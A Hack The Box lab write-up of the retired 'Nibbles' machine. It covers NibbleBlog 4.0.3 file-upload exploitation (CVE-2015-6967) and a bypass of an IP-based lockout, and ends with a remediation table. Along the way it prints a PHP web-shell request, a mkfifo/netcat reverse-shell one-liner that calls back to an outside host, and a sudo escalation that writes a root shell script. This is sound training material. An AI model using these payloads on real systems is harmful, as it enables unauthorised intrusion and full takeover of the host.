# Hack The Box — Nibbles

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Ubuntu 16.04)
**Target IP:** 10.10.10.75
**Skills:** IP-ban bypass via SSH local port forwarding, NibbleBlog 4.0.3 authenticated arbitrary file upload (CVE-2015-6967), sudo privilege escalation via a non-existent, attacker-creatable script path
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Nibbles is a short, linear box: a hint in the homepage's source code leads to a NibbleBlog installation, whose known file-upload vulnerability requires admin credentials to exploit. The admin login is protected by an IP-based lockout after failed attempts, which is worked around by tunneling requests through a different local source address via SSH port forwarding — at which point a default/weak admin password is enough to get in. From there, a documented NibbleBlog plugin upload flaw gives code execution, and privilege escalation comes from a `sudo` rule permitting a script that doesn't actually exist yet, letting the low-privilege user create and fully control its contents.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | Apache |

### Web enumeration
The homepage shows only a plain "hello world" message, but its **page source** references a path, `/nibbleblog`, not linked anywhere in the visible UI. Visiting it shows a **NibbleBlog** installation — an open-source PHP blogging engine — whose footer identifies the product but not the version. Directory brute-forcing against `/nibbleblog` turns up a `README` file that discloses the exact version: **4.0.3**, codename "Coffee."

Searching for known vulnerabilities against this specific version turns up a documented **authenticated arbitrary file upload** flaw (also packaged as a Metasploit module), but exploiting it requires admin credentials to NibbleBlog's `admin.php` login first.

### Bypassing the IP-based lockout
Submitting a handful of guessed admin credentials triggers an **IP-based lockout** rather than a per-account one — meaning the attacking machine's source IP itself gets banned rather than the `admin` account. Since the block is tied to the connecting IP rather than anything account-specific, it can be sidestepped by making requests appear to originate from a different address: generating an SSH key and establishing a **local port forward** through the target's own SSH service routes traffic back out through a different effective path:
```bash
ssh -i root.key -L9000:10.10.10.75:80 10.10.14.74
```
Requests to `localhost:9000` are now tunneled to the target's web server without tripping the same ban state tracked against the original direct connection. From here, a weak, guessable credential pair succeeds:
```
creds : admin : nibbles
```

## Initial Access

**Technique: NibbleBlog 4.0.3 authenticated arbitrary file upload (CVE-2015-6967)**

NibbleBlog ships a default plugin called **"My Image,"** intended to let an authenticated admin upload an image to accompany blog content. The vulnerability: the plugin's upload handler **preserves the original file extension of whatever is uploaded** without verifying that the content is actually a valid image — meaning a file named with a `.php` extension is accepted and stored as-is, and because it lands inside the web root, requesting it directly causes Apache/PHP to execute it as a script rather than serve it as static content.

Logging into the admin panel with the recovered credentials and navigating to:
```
Plugins > My Image > Configure
```
a PHP file (a simple web shell, or a direct reverse-shell payload) is uploaded through the image-upload form. NibbleBlog stores plugin-uploaded files at a predictable, known path:
```
/nibbleblog/content/private/plugins/my_image/image.php
```
Confirming code execution directly via a GET parameter:
```
http://10.10.10.75/nibbleblog/content/private/plugins/my_image/image.php?cmd=whoami
```
returns `nibbler`, confirming the account the web server runs as. Swapping to a full reverse shell payload (URL-encoded in the same `cmd` parameter, or via a dedicated uploaded `cmd.php` driven through Burp Repeater):
```bash
nc -nlvp 9001
```
```
image.php?cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.74 9001 >/tmp/f
```
This returns an interactive shell as `nibbler`:
```bash
python3 -c "import pty;pty.spawn('/bin/bash')"
```

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Sudo rule for a script path that doesn't exist yet, created and fully controlled by the low-privilege user**

```bash
sudo -l
```
shows:
```
(root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```
Attempting to inspect or run the referenced script shows the path **doesn't actually exist** — neither the `personal/stuff` directory structure nor `monitor.sh` itself has been created. Because the `sudo` rule grants execution rights based purely on the **path string**, with no check that the file exists, is owned by root, or hasn't been tampered with, `nibbler` (who has normal write access within their own home directory) can simply **create the entire path and file from scratch**, making the content of "the script root is allowed to run" fully attacker-controlled:
```bash
mkdir -p /home/nibbler/personal/stuff
cd /home/nibbler/personal/stuff
```
```bash
echo '#!/bin/bash' > monitor.sh
echo 'bash -i' >> monitor.sh
chmod +x monitor.sh
```
```bash
sudo ./monitor.sh
```
Since `sudo` executes whatever is now present at that path as root (per the `NOPASSWD` rule), this spawns an interactive root shell.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Hidden path disclosed in HTML source | A reference to `/nibbleblog` was left in page source/comments despite not being linked in the visible site | Avoid leaving unused or internal-only references in client-visible source; treat any disclosed path as a potential enumeration starting point |
| IP-based (rather than account-based) login lockout | Failed-login protection banned the connecting source IP, which is trivially bypassable via a different network path (VPN, proxy, SSH tunnel) | Use account-based lockout/backoff (with CAPTCHA or MFA as additional layers) rather than relying solely on source-IP-based rate limiting |
| NibbleBlog 4.0.3 arbitrary file upload (CVE-2015-6967) | "My Image" plugin preserved uploaded files' original extensions without validating actual file content | Upgrade NibbleBlog to a patched version; validate uploaded file content/MIME type server-side regardless of extension, and serve uploads from a location that disallows script execution |
| Sudo rule referencing a non-existent, user-creatable script path | `sudo` granted execution rights by path alone, with the target file absent and the containing directory writable by the permitted user | Ensure any script granted via `sudo` already exists, is owned by root, and lives in a directory not writable by the user it's granted to; never grant `sudo` rights to a path that could be freely created or modified by the grantee |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- SSH (local port forwarding for IP-ban bypass)
- Searchsploit (NibbleBlog 4.0.3 file-upload reference)
- Netcat
- Burp Suite (optional, for driving the uploaded shell)
